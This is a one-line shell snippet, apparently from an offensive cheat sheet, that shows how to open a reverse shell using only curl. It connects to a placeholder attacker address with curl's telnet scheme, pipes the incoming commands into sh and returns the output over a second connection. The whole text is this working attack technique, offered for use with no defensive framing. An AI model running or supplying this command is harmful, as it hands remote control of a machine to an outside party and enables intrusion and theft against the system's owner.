With only `curl`:
```sh
X='curl -Ns telnet://{IP}:{PORT}'; $X </dev/null 2>&1 | sh 2>&1 | $X >/dev/null
```